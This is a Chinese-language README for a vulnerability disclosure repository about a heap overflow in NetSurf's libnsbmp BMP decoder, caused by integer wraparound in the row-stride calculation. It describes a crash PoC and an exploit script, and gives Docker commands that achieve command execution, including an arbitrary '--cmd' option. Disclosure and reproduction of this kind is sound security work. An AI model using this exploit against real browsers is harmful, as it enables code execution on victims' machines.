# NetSurf libnsbmp 堆越界写漏洞

## 漏洞概述

NetSurf 的 BMP 解码库 libnsbmp 用 32 位无符号算术计算行跨距，宽度接近 `INT32_MAX` 的 BMP 使乘法回绕，解码循环把像素写到分配的缓冲区之外；越界写覆盖堆上的图形表面对象，在 Debian i386 包上导致浏览器进程内的任意命令执行。

## 目录结构

```text
.
├── README.md
├── docs/
│   ├── REPORT_ZH.md
│   ├── REPORT_EN.md
│   └── poc-trixie.png
└── poc/
    ├── docker-compose.yml
    ├── Dockerfile
    └── exp/
        ├── crash.py
        └── exp.py
```

| 路径 | 说明 |
| --- | --- |
| `docs/REPORT_ZH.md` | 中文分析报告：概述、影响版本、根因、利用分析、修复建议 |
| `docs/REPORT_EN.md` | 英文分析报告 |
| `poc/Dockerfile` | Debian i386 镜像，安装 `netsurf-fb` 与 `python3` |
| `poc/docker-compose.yml` | 单容器编排 |
| `poc/exp/crash.py` | 最小崩溃 PoC：74 字节 BMP，解码时进程收到 SIGSEGV |
| `poc/exp/exp.py` | 生成载荷、启动本地 HTTP 服务并按 PIE 基址逐个尝试 |

## 复现命令

宿主机只需 Docker，不需要 32 位工具链。

```sh
cd poc
docker compose up -d --build
docker compose exec target python3 /opt/poc/exp/exp.py
```

命中时输出 PIE 基址与被执行的命令结果：

```text
SUCCESS attempt=334 base=0x565a3000
uid=0(root) gid=0(root) groups=0(root)
```

仅证明越界写（netsurf-fb 收到 SIGSEGV）：

```sh
docker compose exec target python3 /opt/poc/exp/crash.py
```

```text
netsurf-fb exit=-11
```

执行其他命令：

```sh
docker compose exec target python3 /opt/poc/exp/exp.py --cmd 'id > /tmp/win.txt'
```

`--cmd` 指定的命令需要写 `/tmp/win.txt`，脚本以该文件作为命中标记。清理环境：

```sh
docker compose down -v
```
